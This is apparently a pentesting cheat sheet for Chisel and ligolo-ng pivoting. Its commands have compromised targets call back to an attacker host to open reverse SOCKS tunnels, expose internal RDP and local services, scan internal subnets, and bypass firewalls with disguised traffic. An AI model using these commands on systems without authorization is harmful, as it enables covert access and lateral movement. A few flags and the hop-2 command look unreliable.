---
title: Chisel
description: >-
  Chisel TCP and SOCKS tunnels with forward and reverse listeners, explicit bindings, authentication, and fingerprint pinning.
icon: wave-square
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Chisel

## Chisel — Cheat Sheet

{% hint style="info" %}
**What is Chisel?**

Chisel carries TCP or UDP streams inside an HTTP transport secured with SSH. A normal remote listens on the client side; an R: remote listens on the server side when reverse forwarding is enabled.
{% endhint %}

<details open>

<summary>Server Setup (Attacker)</summary>

{% code title="Start reverse tunnel server on port 8080 (allows clients to push tunnels)" overflow="wrap" %}
```bash
chisel server -p 8080 --reverse
```
{% endcode %}

{% code title="Server with TLS using Let&#x27;s Encrypt cert (port 443 for firewall bypass)" overflow="wrap" %}
```bash
chisel server -p 443 --reverse --tls-domain attacker.com
```
{% endcode %}

{% code title="Server with authentication" overflow="wrap" %}
```bash
chisel server -p 8080 --reverse --auth user:pass
```
{% endcode %}

{% code title="Server with SOCKS5 support" overflow="wrap" %}
```bash
chisel server -p 8080 --reverse --socks5
```
{% endcode %}

</details>

<details open>

<summary>Client Commands (Target)</summary>

{% code title="Reverse SOCKS5 proxy on attacker port 1080 (default)" overflow="wrap" %}
```bash
chisel client 10.10.14.2:8080 R:socks
```
{% endcode %}

{% code title="Reverse SOCKS5 proxy on attacker port 1080 (explicit)" overflow="wrap" %}
```bash
chisel client 10.10.14.2:8080 R:1080:socks
```
{% endcode %}

{% code title="Reverse port forward — expose internal RDP to attacker" overflow="wrap" %}
```bash
chisel client 10.10.14.2:8080 R:3389:192.168.1.100:3389
```
{% endcode %}

{% code title="Expose target&#x27;s localhost:8080 on attacker as port 8888" overflow="wrap" %}
```bash
chisel client 10.10.14.2:8080 R:8888:127.0.0.1:8080
```
{% endcode %}

{% code title="Forward tunnel — connect to internal host via attacker port 3000" overflow="wrap" %}
```bash
chisel client 10.10.14.2:8080 3000:192.168.1.100:3000
```
{% endcode %}

{% code title="Client with authentication" overflow="wrap" %}
```bash
chisel client 10.10.14.2:8080 --auth user:pass R:socks
```
{% endcode %}

</details>

<details open>

<summary>proxychains Configuration</summary>

{% code title="Add chisel SOCKS5 proxy to proxychains config" overflow="wrap" %}
```bash
echo "socks5 127.0.0.1 1080" >> /etc/proxychains4.conf
```
{% endcode %}

{% code title="Nmap through chisel tunnel via proxychains (TCP only)" overflow="wrap" %}
```text
proxychains nmap -sT -Pn 192.168.1.0/24
```
{% endcode %}

{% code title="curl through tunnel" overflow="wrap" %}
```text
proxychains curl http://192.168.1.100/
```
{% endcode %}

{% code title="Run exploit through tunnel" overflow="wrap" %}
```text
proxychains python3 exploit.py
```
{% endcode %}

{% code title="SSH to internal host through tunnel" overflow="wrap" %}
```text
proxychains ssh user@192.168.1.100
```
{% endcode %}

</details>

<details open>

<summary>Multi-Hop Pivoting</summary>

{% code title="Hop 1: Create SOCKS tunnel from Target1 to Attacker" overflow="wrap" %}
```bash
# Hop 1 (Attacker → Target1):
chisel server -p 8080 --reverse  # attacker
chisel client 10.10.14.2:8080 R:1080:socks  # target1
```
{% endcode %}

{% code title="Hop 2: Tunnel from Target2 through Target1 to Attacker (use different port 8081/1081)" overflow="wrap" %}
```text
# Hop 2 (Target1 → Target2 via Hop1):
proxychains chisel client 10.10.14.2:8081 R:1081:socks  # run on target1 via socks
```
{% endcode %}

{% code title="Reach second subnet through double pivot" overflow="wrap" %}
```text
proxychains4 -f /etc/proxychains4.conf nmap -sT 172.16.0.0/24
```
{% endcode %}

</details>

<details open>

<summary>Firewall Bypass Techniques</summary>

{% code title="Use port 443 — commonly allowed outbound through firewalls" overflow="wrap" %}
```bash
chisel server -p 443 --reverse
```
{% endcode %}

{% code title="Use port 80 — HTTP traffic often allowed outbound" overflow="wrap" %}
```bash
chisel server -p 80 --reverse
```
{% endcode %}

{% code title="Disguise traffic with browser User-Agent" overflow="wrap" %}
```bash
chisel client --header "User-Agent: Mozilla/5.0" attacker.com:443 R:socks
```
{% endcode %}

{% code title="TLS without cert verification (testing only)" overflow="wrap" %}
```bash
chisel server -p 8080 --reverse --tls-skip-verify
```
{% endcode %}

</details>

<details open>

<summary>Alternative: ligolo-ng</summary>

{% code title="ligolo-ng proxy server (better than chisel for complex networks)" overflow="wrap" %}
```bash
./proxy -selfcert -laddr 0.0.0.0:11601  # attacker
```
{% endcode %}

{% code title="ligolo-ng agent on target" overflow="wrap" %}
```bash
./agent -connect 10.10.14.2:11601 -ignore-cert  # target
```
{% endcode %}

{% code title="Add route — full network access without proxychains" overflow="wrap" %}
```bash
ip route add 192.168.1.0/24 dev ligolo  # attacker
```
{% endcode %}

</details>
